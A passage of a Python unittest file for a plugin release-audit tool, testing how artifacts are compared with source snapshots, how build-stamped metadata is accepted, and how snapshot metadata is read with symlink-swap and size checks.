                    source_root=source_dir,
                )

        self.assertEqual(len(scanned_paths), 2)
        self.assertEqual(scanned_paths.count(Path(artifact_dir)), 1)
        self.assertEqual(scanned_paths.count(Path(source_dir)), 1)
        self.assertEqual(status.status, "found_issue")
        self.assertEqual(len(findings), 2)

    def test_failed_source_root_is_not_reported_as_passed(self):
        with tempfile.TemporaryDirectory() as artifact_dir:
            with (
                patch("shutil.which", return_value="/usr/bin/trivy"),
                patch.object(
                    ap,
                    "_run_scanner",
                    return_value=(True, self._trivy_json([]), ""),
                ) as scanner,
            ):
                status, findings = ap.run_trivy(
                    artifact_dir,
                    self._policy(),
                    source_root="/no/where",
                )

        self.assertEqual(status.status, "failed")
        self.assertEqual(findings, [])
        self.assertIn("source_root", status.detail)
        scanner.assert_called_once()


class TestSourceArtifactDiffSnapshot(unittest.TestCase):
    def _mk_source_snapshot(
        self, files: dict[str, bytes | str], *, symlinks: dict[str, str] | None = None
    ) -> audit_source_snapshot.SourceSnapshot:
        symlinks = {} if symlinks is None else symlinks
        source_dir = Path(tempfile.mkdtemp(prefix="audit-source-snapshot-"))
        self.addCleanup(lambda: source_dir.exists() and shutil.rmtree(source_dir))

        entries: list[audit_source_snapshot.SourceInventoryEntry] = []
        for rel, payload in files.items():
            rel_path = rel.replace("\\", "/")
            path = source_dir / rel_path
            path.parent.mkdir(parents=True, exist_ok=True)
            raw = payload if isinstance(payload, bytes) else payload.encode("utf-8")
            path.write_bytes(raw)
            entries.append(
                audit_source_snapshot.SourceInventoryEntry(
                    path=rel_path,
                    kind="file",
                    size_bytes=len(raw),
                    git_blob_sha1=ap.git_blob_sha1(raw),
                    mode="100644",
                )
            )

        for rel, target in symlinks.items():
            rel_path = rel.replace("\\", "/")
            target_raw = target.encode("utf-8", errors="surrogateescape")
            entries.append(
                audit_source_snapshot.SourceInventoryEntry(
                    path=rel_path,
                    kind="symlink",
                    size_bytes=len(target_raw),
                    git_blob_sha1=ap.git_blob_sha1(target_raw),
                    mode="120000",
                    symlink_target=target,
                )
            )

        return audit_source_snapshot.SourceSnapshot(
            repository="https://github.com/o/r",
            commit_sha="a" * 40,
            source_url="https://codeload.github.com/o/r/tar.gz/" + ("a" * 40),
            archive_sha256="0" * 64,
            archive_size_bytes=0,
            source_root=str(source_dir),
            inventory=tuple(entries),
            plugin_json=(
                files.get("plugin.json", "").encode("utf-8")
                if isinstance(files.get("plugin.json"), str)
                else files.get("plugin.json")
            ),
            package_json=(
                files.get("package.json", "").encode("utf-8")
                if isinstance(files.get("package.json"), str)
                else files.get("package.json")
            ),
        )

    def _snapshot_compare(
        self,
        extract_files: dict[str, bytes | str],
        snapshot: audit_source_snapshot.SourceSnapshot,
        ref: str = "v1",
        source_open_side_effect=None,
        executable_paths: set[str] | None = None,
    ):
        executable_paths = executable_paths or set()
        with (
            tempfile.TemporaryDirectory() as extract_dir,
            patch.object(
                ap,
                "_gh_get",
                side_effect=AssertionError("_gh_get should not be used"),
            ),
        ):
            for rel, payload in extract_files.items():
                path = Path(extract_dir, rel.replace("\\", "/"))
                path.parent.mkdir(parents=True, exist_ok=True)
                if isinstance(payload, str):
                    payload = payload.encode("utf-8")
                path.write_bytes(payload)
                if rel in executable_paths:
                    path.chmod(path.stat().st_mode | stat.S_IXUSR)
            if source_open_side_effect is None:
                return ap.compare_source_and_artifact_from_snapshot(
                    extract_dir,
                    snapshot,
                    ref,
                )

            def _open(file, *args, **kwargs):
                return source_open_side_effect(file, *args, **kwargs)

            with patch("builtins.open", side_effect=_open):
                return ap.compare_source_and_artifact_from_snapshot(
                    extract_dir,
                    snapshot,
                    ref,
                )

    def _build_stamp(
        self,
        path: str,
        source: dict,
        artifact: dict,
        version: str = "1.0.1-dev.gabc",
    ) -> bool:
        return ap._metadata_diff_is_build_stamped(
            path,
            json.dumps(source).encode(),
            json.dumps(artifact).encode(),
            version,
        )

    def _snapshot_metadata_compare(
        self,
        source_files: dict[str, bytes | str],
        artifact_files: dict[str, bytes | str],
        ref: str = "v1.0.1-dev.gabc",
    ):
        snapshot = self._mk_source_snapshot(source_files)
        source_root = Path(snapshot.source_root).resolve()
        original_open = open

        def deny_source_open(file, *args, **kwargs):
            absolute_path = os.path.abspath(file)
            if absolute_path == str(source_root) or absolute_path.startswith(
                f"{source_root}{os.path.sep}"
            ):
                raise AssertionError(
                    "metadata comparison must use captured snapshot bytes"
                )
            return original_open(file, *args, **kwargs)

        return self._snapshot_compare(
            {f"plugin/{path}": content for path, content in artifact_files.items()},
            snapshot,
            ref=ref,
            source_open_side_effect=deny_source_open,
        )

    def test_exact_package_version_build_stamp_is_allowed(self):
        self.assertTrue(
            self._build_stamp(
                "package.json",
                {"name": "plugin", "version": "1.0.0"},
                {"name": "plugin", "version": "1.0.1-dev.gabc"},
            )
        )

    def test_exact_debug_flag_removal_build_stamp_is_allowed(self):
        self.assertTrue(
            self._build_stamp(
                "plugin.json",
                {
                    "name": "Plugin",
                    "version": "1.0.1-dev.gabc",
                    "flags": ["debug", "root"],
                },
                {"name": "Plugin", "version": "1.0.1-dev.gabc", "flags": ["root"]},
            )
        )

    def test_exact_publish_image_build_stamp_is_allowed(self):
        self.assertTrue(
            self._build_stamp(
                "plugin.json",
                {
                    "name": "Plugin",
                    "version": "1.0.1-dev.gabc",
                    "publish": {
                        "image": "https://raw.githubusercontent.com/o/r/main/icon.png"
                    },
                },
                {
                    "name": "Plugin",
                    "version": "1.0.1-dev.gabc",
                    "publish": {
                        "image": "https://raw.githubusercontent.com/o/r/v1.0.1-dev.gabc/icon.png"
                    },
                },
            )
        )

    def test_arbitrary_version_build_stamp_is_rejected(self):
        self.assertFalse(
            self._build_stamp(
                "package.json",
                {"name": "plugin", "version": "1.0.0"},
                {"name": "plugin", "version": "999.0.0"},
            )
        )

    def test_unrelated_metadata_build_drift_is_rejected(self):
        self.assertFalse(
            self._build_stamp(
                "plugin.json",
                {"name": "Plugin", "version": "1.0.0", "flags": ["debug"]},
                {"name": "Renamed", "version": "1.0.1-dev.gabc", "flags": []},
            )
        )

    def test_reordered_non_debug_flags_build_stamp_is_rejected(self):
        self.assertFalse(
            self._build_stamp(
                "plugin.json",
                {
                    "name": "Plugin",
                    "version": "1.0.1-dev.gabc",
                    "flags": ["root", "debug", "network"],
                },
                {
                    "name": "Plugin",
                    "version": "1.0.1-dev.gabc",
                    "flags": ["network", "root"],
                },
            )
        )

    def test_near_match_publish_image_build_stamp_is_rejected(self):
        self.assertFalse(
            self._build_stamp(
                "plugin.json",
                {
                    "name": "Plugin",
                    "version": "1.0.1-dev.gabc",
                    "publish": {
                        "image": "https://raw.githubusercontent.com/o/r/mainly/icon.png"
                    },
                },
                {
                    "name": "Plugin",
                    "version": "1.0.1-dev.gabc",
                    "publish": {
                        "image": "https://raw.githubusercontent.com/o/r/v1.0.1-dev.gabc/icon.png"
                    },
                },
            )
        )

    def test_legacy_entropy_heuristic_remains_absent(self):
        self.assertFalse(hasattr(ap, "_shannon_entropy"))

    def test_snapshot_adapter_allows_combined_decky_metadata_stamps(self):
        source_plugin = json.dumps(
            {
                "name": "Syncthing",
                "version": "1.0.0",
                "flags": ["debug"],
                "publish": {
                    "image": "https://raw.githubusercontent.com/o/r/main/assets/icon.png"
                },
            }
        )
        artifact_plugin = json.dumps(
            {
                "name": "Syncthing",
                "version": "1.0.1-dev.gabc",
                "flags": [],
                "publish": {
                    "image": "https://raw.githubusercontent.com/o/r/v1.0.1-dev.gabc/assets/icon.png"
                },
            }
        )
        source_package = json.dumps(
            {"name": "syncthing", "version": "1.0.0", "private": True}
        )
        artifact_package = json.dumps(
            {"name": "syncthing", "version": "1.0.1-dev.gabc", "private": True}
        )

        summary, findings, status = self._snapshot_metadata_compare(
            {"plugin.json": source_plugin, "package.json": source_package},
            {"plugin.json": artifact_plugin, "package.json": artifact_package},
        )

        self.assertEqual(status.status, "passed")
        self.assertEqual(summary["modified_source_files"], [])
        self.assertEqual(findings, [])

    def test_snapshot_adapter_flags_non_debug_metadata_drift(self):
        source = json.dumps({"name": "Syncthing", "version": "1.0.0", "flags": []})
        artifact = json.dumps(
            {"name": "Syncthing", "version": "1.0.0", "flags": ["root"]}
        )

        summary, findings, status = self._snapshot_metadata_compare(
            {"plugin.json": source}, {"plugin.json": artifact}
        )

        self.assertEqual(status.status, "found_issue")
        self.assertEqual(summary["modified_source_files"], ["plugin/plugin.json"])
        self.assertEqual(
            [finding.rule_id for finding in findings], ["MODIFIED_SOURCE_FILE"]
        )

    def test_snapshot_adapter_flags_malformed_metadata(self):
        source = json.dumps({"name": "Syncthing", "version": "1.0.0", "flags": []})

        summary, findings, status = self._snapshot_metadata_compare(
            {"plugin.json": source}, {"plugin.json": "{not-json"}
        )

        self.assertEqual(status.status, "found_issue")
        self.assertEqual(summary["modified_source_files"], ["plugin/plugin.json"])
        self.assertEqual(
            [finding.rule_id for finding in findings], ["MODIFIED_SOURCE_FILE"]
        )

    def test_snapshot_adapter_flags_zip_only_python_script(self):
        snapshot = self._mk_source_snapshot({"plugin/main.py": b"print('source')"})
        summary, findings, status = self._snapshot_compare(
            {"plugin/extra.py": b"print('artifact')"}, snapshot
        )

        self.assertEqual(status.status, "found_issue")
        self.assertEqual(summary["zip_only_scripts"], ["plugin/extra.py"])
        self.assertEqual(summary["zip_only_executables"], [])
        self.assertEqual([finding.rule_id for finding in findings], ["ZIP_ONLY_SCRIPT"])

    def test_snapshot_adapter_flags_zip_only_shebang_script(self):
        snapshot = self._mk_source_snapshot({"plugin/main.py": b"print('source')"})
        summary, findings, status = self._snapshot_compare(
            {"plugin/run": "#!/bin/sh\necho ok\n"}, snapshot
        )

        self.assertEqual(status.status, "found_issue")
        self.assertEqual(summary["zip_only_scripts"], ["plugin/run"])
        self.assertEqual(summary["zip_only_executables"], [])
        self.assertEqual([finding.rule_id for finding in findings], ["ZIP_ONLY_SCRIPT"])

    def test_snapshot_adapter_flags_zip_only_executable_text_script(self):
        snapshot = self._mk_source_snapshot({"plugin/main.py": b"print('source')"})
        summary, findings, status = self._snapshot_compare(
            {"plugin/tool": "echo hi\n"},
            snapshot,
            executable_paths={"plugin/tool"},
        )

        self.assertEqual(status.status, "found_issue")
        self.assertEqual(summary["zip_only_scripts"], ["plugin/tool"])
        self.assertEqual(summary["zip_only_executables"], [])
        self.assertEqual([finding.rule_id for finding in findings], ["ZIP_ONLY_SCRIPT"])

    def test_snapshot_adapter_does_not_flag_matching_source_script(self):
        snapshot = self._mk_source_snapshot({"plugin/main.py": b"print('source')"})
        summary, findings, status = self._snapshot_compare(
            {"plugin/main.py": b"print('source')"}, snapshot
        )

        self.assertEqual(status.status, "passed")
        self.assertEqual(summary["zip_only_scripts"], [])
        self.assertEqual(summary["zip_only_executables"], [])
        self.assertEqual(findings, [])

    def test_snapshot_adapter_accepts_identical_files_moved_by_packaging(self):
        elf = b"\x7fELF\x02\x01\x01\x00abc"
        snapshot = self._mk_source_snapshot(
            {
                "backend/main.py": b"print('a')\nprint('b')\n",
                "backend/util.py": b"print('util')\n",
                "backend/bin/helper": elf,
            }
        )
        summary, findings, status = self._snapshot_compare(
            {
                "plugin/main.py": b"print('a')\r\nprint('b')\r\n",
                "plugin/util.py": b"print('util')\n",
                "plugin/bin/helper": elf,
            },
            snapshot,
        )

        self.assertEqual(status.status, "passed")
        self.assertEqual(summary["zip_only_scripts"], [])
        self.assertEqual(summary["zip_only_executables"], [])
        self.assertEqual(findings, [])

    def test_snapshot_adapter_flags_moved_files_that_changed_or_were_renamed(self):
        snapshot = self._mk_source_snapshot(
            {
                "backend/main.py": b"print('source')\n",
                "backend/util.py": b"print('util')\n",
            }
        )
        summary, findings, status = self._snapshot_compare(
            {
                "plugin/main.py": b"print('changed')\n",
                "plugin/renamed.py": b"print('util')\n",
            },
            snapshot,
        )

        self.assertEqual(status.status, "found_issue")
        self.assertEqual(
            summary["zip_only_scripts"], ["plugin/main.py", "plugin/renamed.py"]
        )
        self.assertEqual({f.rule_id for f in findings}, {"ZIP_ONLY_SCRIPT"})

    def test_snapshot_adapter_classifies_elf_only_as_executable(self):
        snapshot = self._mk_source_snapshot({"plugin/main.py": b"print('source')"})
        summary, findings, status = self._snapshot_compare(
            {"plugin/helper": b"\x7fELF\x02\x01\x01\x00abc"}, snapshot
        )

        self.assertEqual(status.status, "found_issue")
        self.assertEqual(summary["zip_only_executables"], ["plugin/helper"])
        self.assertEqual(summary["zip_only_scripts"], [])
        self.assertEqual(
            [finding.rule_id for finding in findings], ["ZIP_ONLY_EXECUTABLE"]
        )

    def test_snapshot_adapter_ignores_normal_compiled_and_data_assets(self):
        snapshot = self._mk_source_snapshot({"plugin/main.py": b"print('source')"})
        summary, findings, status = self._snapshot_compare(
            {
                "plugin/main.py": b"print('source')",
                "plugin/dist/index.js": "var a=1; /* minified bundle */",
                "plugin/dist/index.js.map": '{"version":3}',
                "plugin/data.json": '{"k":1}',
                "plugin/style.css": "body{}",
                "plugin/assets/logo.png": b"\x89PNG\r\n\x1a\n",
            },
            snapshot,
        )

        self.assertEqual(status.status, "passed")
        self.assertEqual(summary["modified_source_files"], [])
        self.assertEqual(summary["zip_only_executables"], [])
        self.assertEqual(summary["zip_only_scripts"], [])
        self.assertEqual(findings, [])

    def test_snapshot_adapter_detects_modified_and_matching_files(self):
        snapshot = self._mk_source_snapshot({"plugin/main.py": b"print('original')"})
        summary, findings, status = self._snapshot_compare(
            {"plugin/main.py": b"print('original')"},
            snapshot,
        )
        self.assertEqual(status.status, "passed")
        self.assertTrue(summary["checked"])
        self.assertEqual(summary["modified_source_files"], [])
        self.assertEqual(findings, [])

    def test_snapshot_adapter_flags_modified_source_file(self):
        snapshot = self._mk_source_snapshot({"plugin/main.py": b"print('original')"})
        summary, findings, status = self._snapshot_compare(
            {"plugin/main.py": b"print('modified')"},
            snapshot,
        )
        self.assertEqual(status.status, "found_issue")
        self.assertIn("plugin/main.py", summary["modified_source_files"])
        self.assertIn("MODIFIED_SOURCE_FILE", {f.rule_id for f in findings})

    def test_snapshot_adapter_normalizes_crlf_differences(self):
        snapshot = self._mk_source_snapshot({"plugin/main.py": "print('x')\n"})
        summary, findings, status = self._snapshot_compare(
            {"plugin/main.py": "print('x')\r\n"},
            snapshot,
        )
        self.assertEqual(status.status, "passed")
        self.assertEqual(summary["modified_source_files"], [])
        self.assertEqual(findings, [])

    def test_snapshot_adapter_build_stamped_metadata(self):
        snapshot = self._mk_source_snapshot(
            {"plugin.json": json.dumps({"name": "Syncthing", "version": "1.0.0"})}
        )
        summary, findings, status = self._snapshot_compare(
            {
                "plugin/plugin.json": json.dumps(
                    {"name": "Syncthing", "version": "1.0.1-dev.gabc"}
                )
            },
            snapshot,
            ref="v1.0.1-dev.gabc",
        )
        self.assertEqual(status.status, "passed")
        self.assertEqual(summary["modified_source_files"], [])
        self.assertEqual(findings, [])

    def test_snapshot_adapter_case_insensitive_matching(self):
        snapshot = self._mk_source_snapshot({"plugin/MAIN.PY": b"print('x')"})
        summary, findings, status = self._snapshot_compare(
            {"plugin/main.py": b"print('x')"},
            snapshot,
        )
        self.assertEqual(status.status, "passed")
        self.assertEqual(findings, [])
        self.assertTrue(summary["checked"])

    def test_snapshot_adapter_leading_artifact_directory(self):
        snapshot = self._mk_source_snapshot({"main.py": b"print('x')"})
        summary, findings, status = self._snapshot_compare(
            {"plugin/main.py": b"print('x')"},
            snapshot,
        )
        self.assertEqual(status.status, "passed")
        self.assertEqual(findings, [])
        self.assertEqual(summary["modified_source_files"], [])

    def test_snapshot_adapter_zip_only_executable_and_script(self):
        snapshot = self._mk_source_snapshot({"plugin/main.py": b"print('x')"})
        summary, findings, status = self._snapshot_compare(
            {
                "plugin/main.py": b"print('x')",
                "plugin/extra-bin": b"\x7fELF\x02\x01\x01\x00abc",
                "plugin/extra-script": "#!/bin/sh\necho hi\n",
            },
            snapshot,
        )
        self.assertEqual(status.status, "found_issue")
        self.assertIn("plugin/extra-bin", summary["zip_only_executables"])
        self.assertIn("plugin/extra-script", summary["zip_only_scripts"])
        self.assertIn("ZIP_ONLY_EXECUTABLE", {f.rule_id for f in findings})
        self.assertIn("ZIP_ONLY_SCRIPT", {f.rule_id for f in findings})

    def test_snapshot_adapter_uses_symlink_blob_payload(self):
        snapshot = self._mk_source_snapshot(
            {"plugin/main.py": b"print('x')"},
            symlinks={"plugin/link": "payload-target"},
        )
        source_root = Path(snapshot.source_root).resolve()
        original_open = open

        def deny_source_open(file, *args, **kwargs):
            abs_path = os.path.abspath(file)
            if abs_path == str(source_root) or abs_path.startswith(
                f"{source_root}{os.path.sep}"
            ):
                raise AssertionError("source snapshot file should not be read")
            return original_open(file, *args, **kwargs)

        summary, findings, status = self._snapshot_compare(
            {"plugin/link": "payload-target", "plugin/main.py": b"print('x')"},
            snapshot,
            source_open_side_effect=deny_source_open,
        )
        self.assertEqual(status.status, "passed")
        self.assertEqual(summary["modified_source_files"], [])
        self.assertEqual(findings, [])

    def test_snapshot_adapter_root_metadata_passes_without_source_metadata_reads(
        self,
    ):
        payload = json.dumps({"name": "Syncthing", "version": "1.0.0"}).encode()
        source_snapshot = self._mk_source_snapshot({"plugin.json": payload})
        snapshot = audit_source_snapshot.SourceSnapshot(
            repository=source_snapshot.repository,
            commit_sha=source_snapshot.commit_sha,
            source_url=source_snapshot.source_url,
            archive_sha256=source_snapshot.archive_sha256,
            archive_size_bytes=source_snapshot.archive_size_bytes,
            source_root=source_snapshot.source_root,
            inventory=source_snapshot.inventory,
            plugin_json=b"{invalid captured plugin json",
            package_json=source_snapshot.package_json,
        )
        original_open = ap.os.open

        def deny_source_open(file, flags, *args, **kwargs):
            if file == "plugin.json" and not (flags & ap.os.O_DIRECTORY):
                raise AssertionError("source snapshot file should not be read")
            return original_open(file, flags, *args, **kwargs)

        with patch.object(ap.os, "open", side_effect=deny_source_open):
            summary, findings, status = self._snapshot_compare(
                {"plugin.json": payload},
                snapshot,
                ref="v1.0.0",
            )
        self.assertEqual(status.status, "passed")
        self.assertEqual(findings, [])
        self.assertEqual(summary["modified_source_files"], [])

    def test_snapshot_adapter_nested_metadata_passes_without_source_metadata_reads_when_file_missing(
        self,
    ):
        payload = json.dumps(
            {"name": "Syncthing", "version": "1.0.1-dev.gabc"}
        ).encode()
        snapshot = self._mk_source_snapshot({"plugin/plugin.json": payload})
        source_root = (Path(snapshot.source_root) / "plugin").resolve()
        (source_root / "plugin.json").unlink()
        original_open = ap.os.open

        def deny_source_open(file, flags, *args, **kwargs):
            if file == "plugin.json" and not (flags & ap.os.O_DIRECTORY):
                raise AssertionError("source snapshot file should not be read")
            return original_open(file, flags, *args, **kwargs)

        with patch.object(ap.os, "open", side_effect=deny_source_open):
            summary, findings, status = self._snapshot_compare(
                {"plugin/plugin.json": payload},
                snapshot,
                ref="v1.0.1-dev.gabc",
            )
        self.assertEqual(status.status, "passed")
        self.assertEqual(findings, [])
        self.assertEqual(summary["modified_source_files"], [])

    def test_snapshot_adapter_root_metadata_uses_captured_bytes_when_file_missing(self):
        snapshot = self._mk_source_snapshot(
            {"plugin.json": json.dumps({"name": "Syncthing", "version": "1.0.0"})}
        )
        (Path(snapshot.source_root) / "plugin.json").unlink()
        original_open = ap.os.open

        def deny_source_open(file, flags, *args, **kwargs):
            if file == "plugin.json" and not (flags & ap.os.O_DIRECTORY):
                raise AssertionError("source snapshot file should not be read")
            return original_open(file, flags, *args, **kwargs)

        with patch.object(ap.os, "open", side_effect=deny_source_open):
            summary, findings, status = self._snapshot_compare(
                {
                    "plugin/plugin.json": json.dumps(
                        {"name": "Syncthing", "version": "1.0.1-dev.gabc"}
                    )
                },
                snapshot,
                ref="v1.0.1-dev.gabc",
            )
        self.assertEqual(status.status, "passed")
        self.assertEqual(summary["modified_source_files"], [])
        self.assertEqual(findings, [])

    def test_snapshot_adapter_rejects_large_local_metadata_read(self):
        source_path = Path(
            "plugin",
            "plugin.json",
        )
        target_size = audit_source_snapshot._SOURCE_METADATA_BYTE_LIMIT + 1
        prefix = b'{"name":"x","value":"'
        suffix = b'"}'
        padding = b"a" * (target_size - len(prefix) - len(suffix))
        source_content = prefix + padding + suffix
        artifact_payload = prefix + b"b" + padding[1:] + suffix
        snapshot = self._mk_source_snapshot({str(source_path): source_content})
        original_fdopen = ap.os.fdopen
        read_sizes: list[int] = []

        class _BoundedReader:
            def __init__(self, inner):
                self.inner = inner
                self.read_count = 0

            def read(self, size: int = -1):
                if size == -1:
                    raise AssertionError("unbounded metadata read blocked")
                read_sizes.append(size)
                self.read_count += 1
                if self.read_count == 1:
                    if size > audit_source_snapshot._SOURCE_METADATA_BYTE_LIMIT:
                        raise AssertionError("metadata read exceeded bound")
                elif self.read_count == 2:
                    if size > 1:
                        raise AssertionError("metadata read exceeded bound")
                else:
                    raise AssertionError("unexpected metadata read count")
                return self.inner.read(size)

            def __enter__(self):
                self.inner.__enter__()
                return self

            def __exit__(self, exc_type, exc, tb):
                return self.inner.__exit__(exc_type, exc, tb)

            def __getattr__(self, name):
                return getattr(self.inner, name)

        def guarded_fdopen(*args, **kwargs):
            return _BoundedReader(original_fdopen(*args, **kwargs))

        with patch.object(ap.os, "fdopen", side_effect=guarded_fdopen):
            summary, findings, status = self._snapshot_compare(
                {str(source_path): artifact_payload},
                snapshot,
                ref="v1.0.1-dev.gabc",
            )
        self.assertEqual(status.status, "failed")
        self.assertEqual(findings, [])
        self.assertIn("metadata file too large", status.detail or "")
        self.assertEqual(len(read_sizes), 2)
        self.assertLessEqual(
            read_sizes[0], audit_source_snapshot._SOURCE_METADATA_BYTE_LIMIT
        )
        self.assertLessEqual(read_sizes[1], 1)

    def test_snapshot_metadata_rejects_non_canonical_path_without_filesystem_probe(
        self,
    ):
        source_root = Path(tempfile.mkdtemp(prefix="audit-snapshot-root-"))
        self.addCleanup(lambda: shutil.rmtree(source_root, ignore_errors=True))
        entry = audit_source_snapshot.SourceInventoryEntry(
            path="plugin/../plugin.json",
            kind="file",
            size_bytes=2,
            git_blob_sha1="0" * 40,
            mode="100644",
        )
        with patch.object(
            ap.os, "open", side_effect=AssertionError("filesystem open called")
        ):
            with self.assertRaises(ValueError):
                ap._read_snapshot_metadata_file(entry, str(source_root))

    def test_snapshot_metadata_file_descriptor_lifecycle_success(self):
        with tempfile.TemporaryDirectory() as td:
            source_root = Path(td)
            payload = b'{"name":"expected"}'
            source_dir = source_root / "plugin"
            source_dir.mkdir()
            source_file = source_dir / "plugin.json"
            source_file.write_bytes(payload)
            entry = audit_source_snapshot.SourceInventoryEntry(
                path="plugin/plugin.json",
                kind="file",
                size_bytes=len(payload),
                git_blob_sha1=ap.git_blob_sha1(payload),
                mode="100644",
            )

            opened: list[tuple[str, int]] = []
            closed: list[int] = []
            original_open = ap.os.open
            original_close = ap.os.close

            def tracked_open(file, flags, *args, **kwargs):
                fd = original_open(file, flags, *args, **kwargs)
                opened.append((file, fd))
                return fd

            def tracked_close(fd):
                closed.append(fd)
                return original_close(fd)

            with (
                patch.object(ap.os, "open", side_effect=tracked_open),
                patch.object(ap.os, "close", side_effect=tracked_close),
            ):
                read_payload = ap._read_snapshot_metadata_file(entry, str(source_root))
            self.assertEqual(read_payload, payload)
            self.assertEqual(
                [path for path, _ in opened],
                [str(source_root), "plugin", "plugin.json"],
            )
            self.assertEqual(len(opened), 3)
            self.assertEqual(len(closed), 3)
            open_fds = [fd for _, fd in opened]
            self.assertEqual(len(set(open_fds)), len(open_fds))
            self.assertEqual(len(set(closed)), len(closed))
            open_by_fd = {fd: path for path, fd in opened}
            self.assertEqual(
                [open_by_fd[fd] for fd in closed],
                ["plugin.json", "plugin", str(source_root)],
            )

    def test_snapshot_metadata_file_descriptor_lifecycle_validation_failure(self):
        with tempfile.TemporaryDirectory() as td:
            source_root = Path(td)
            payload = b'{"name":"expected"}'
            source_dir = source_root / "plugin"
            source_dir.mkdir()
            source_file = source_dir / "plugin.json"
            source_file.write_bytes(payload)
            entry = audit_source_snapshot.SourceInventoryEntry(
                path="plugin/plugin.json",
                kind="file",
                size_bytes=len(payload),
                git_blob_sha1=ap.git_blob_sha1(payload),
                mode="100644",
            )
            failing_entry = audit_source_snapshot.SourceInventoryEntry(
                path=entry.path,
                kind=entry.kind,
                size_bytes=entry.size_bytes + 1,
                git_blob_sha1=entry.git_blob_sha1,
                mode=entry.mode,
            )

            opened: list[tuple[str, int]] = []
            closed: list[int] = []
            original_open = ap.os.open
            original_close = ap.os.close

            def tracked_open(file, flags, *args, **kwargs):
                fd = original_open(file, flags, *args, **kwargs)
                opened.append((file, fd))
                return fd

            def tracked_close(fd):
                closed.append(fd)
                return original_close(fd)

            with (
                patch.object(ap.os, "open", side_effect=tracked_open),
                patch.object(ap.os, "close", side_effect=tracked_close),
            ):
                with self.assertRaises(ValueError):
                    ap._read_snapshot_metadata_file(failing_entry, str(source_root))
            self.assertEqual(
                [path for path, _ in opened],
                [str(source_root), "plugin", "plugin.json"],
            )
            self.assertEqual(len(opened), 3)
            self.assertEqual(len(closed), 3)
            open_fds = [fd for _, fd in opened]
            self.assertEqual(len(set(open_fds)), len(open_fds))
            self.assertEqual(len(set(closed)), len(closed))
            open_by_fd = {fd: path for path, fd in opened}
            self.assertEqual(
                [open_by_fd[fd] for fd in closed],
                ["plugin.json", "plugin", str(source_root)],
            )

    def test_snapshot_metadata_rejects_final_path_symlink_swap(self):
        with tempfile.TemporaryDirectory() as td:
            source_root = Path(td)
            target_file = source_root / "plugin.source.json"
            target_file.write_text('{"name":"expected"}')
            source_file = source_root / "plugin.json"
            source_file.write_text('{"name":"expected"}')

            payload = target_file.read_bytes()
            entry = audit_source_snapshot.SourceInventoryEntry(
                path="plugin.json",
                kind="file",
                size_bytes=len(payload),
                git_blob_sha1=ap.git_blob_sha1(payload),
                mode="100644",
            )

            original_open = ap.os.open

            def open_with_final_swap(file, flags, *args, **kwargs):
                if file == "plugin.json" and not (flags & ap.os.O_DIRECTORY):
                    source_file.unlink()
                    os.symlink(str(target_file), source_file)
                return original_open(file, flags, *args, **kwargs)

            with patch.object(ap.os, "open", side_effect=open_with_final_swap):
                with self.assertRaises(ValueError) as exc:
                    ap._read_snapshot_metadata_file(entry, str(source_root))
            self.assertIn("Could not read source snapshot metadata", str(exc.exception))

    def test_snapshot_metadata_rejects_ancestor_path_symlink_swap(self):
        with tempfile.TemporaryDirectory() as td:
            source_root = Path(td)
            source_dir = source_root / "plugin"
            source_dir.mkdir()
            source_file = source_dir / "plugin.json"
            payload = b'{"name":"expected"}'
            source_file.write_bytes(payload)
            replacement_dir = source_root / "plugin-replacement"
            replacement_dir.mkdir()
            (replacement_dir / "plugin.json").write_text('{"name":"replacement"}')

            entry = audit_source_snapshot.SourceInventoryEntry(
                path="plugin/plugin.json",
                kind="file",
                size_bytes=len(payload),
                git_blob_sha1=ap.git_blob_sha1(payload),
                mode="100644",
            )

            original_open = ap.os.open

            def open_with_ancestor_swap(file, flags, *args, **kwargs):
                if file == "plugin" and (flags & ap.os.O_DIRECTORY):
                    source_file.unlink()
                    os.rmdir(source_dir)
                    os.symlink(str(replacement_dir), source_dir)
                return original_open(file, flags, *args, **kwargs)

            with patch.object(ap.os, "open", side_effect=open_with_ancestor_swap):
                with self.assertRaises(ValueError) as exc:
                    ap._read_snapshot_metadata_file(entry, str(source_root))
            self.assertIn("Could not read source snapshot metadata", str(exc.exception))

    def test_snapshot_metadata_rejects_root_symlink_or_replacement(self):
        with tempfile.TemporaryDirectory() as td:
            source_root = Path(td) / "real"
            source_root.mkdir()
            payload = b'{"name":"expected"}'
            (source_root / "plugin.json").write_bytes(payload)

            link_root = Path(td) / "alias"
            os.symlink(str(source_root), link_root)

            entry = audit_source_snapshot.SourceInventoryEntry(
                path="plugin.json",
                kind="file",
                size_bytes=len(payload),
                git_blob_sha1=ap.git_blob_sha1(payload),
                mode="100644",
            )

            with self.assertRaises(ValueError) as exc:
                ap._read_snapshot_metadata_file(entry, str(link_root))
            self.assertIn("Could not read source snapshot metadata", str(exc.exception))

    def test_snapshot_metadata_rejects_special_final_node_without_block(self):
        with tempfile.TemporaryDirectory() as td:
            source_root = Path(td)
            fifo_path = source_root / "plugin.json"
            os.mkfifo(fifo_path)
            entry = audit_source_snapshot.SourceInventoryEntry(
                path="plugin.json",
                kind="file",
                size_bytes=0,
                git_blob_sha1="0" * 40,
                mode="100644",
            )
            with self.assertRaises(ValueError) as exc:
                ap._read_snapshot_metadata_file(entry, str(source_root))
            self.assertIn("non-regular", str(exc.exception))

    def test_snapshot_adapter_rejects_local_fallback_metadata_size_hash_mismatch(self):
        with tempfile.TemporaryDirectory() as td:
            source_root = Path(td)
            source_bytes = b'{"name":"expected"}'
            (source_root / "plugin.json").write_bytes(source_bytes)
            entry = audit_source_snapshot.SourceInventoryEntry(
                path="plugin.json",
                kind="file",
                size_bytes=len(source_bytes),
                git_blob_sha1=ap.git_blob_sha1(source_bytes),
                mode="100644",
            )
            snapshot = audit_source_snapshot.SourceSnapshot(
                repository="https://github.com/o/r",
                commit_sha="a" * 40,
                source_url="https://codeload.github.com/o/r/tar.gz/" + ("a" * 40),
                archive_sha256="0" * 64,
                archive_size_bytes=0,
                source_root=str(source_root),
                inventory=(entry,),
                plugin_json=None,
                package_json=None,
            )
            corrupted = audit_source_snapshot.SourceSnapshot(
                repository=snapshot.repository,
                commit_sha=snapshot.commit_sha,
                source_url=snapshot.source_url,
                archive_sha256=snapshot.archive_sha256,
                archive_size_bytes=snapshot.archive_size_bytes,
                source_root=snapshot.source_root,
                inventory=(
                    audit_source_snapshot.SourceInventoryEntry(
                        path=entry.path,
                        kind=entry.kind,
                        size_bytes=entry.size_bytes + 1,
                        git_blob_sha1="0" * 40,
                        mode=entry.mode,
                    ),
                ),
                plugin_json=None,
                package_json=None,
            )
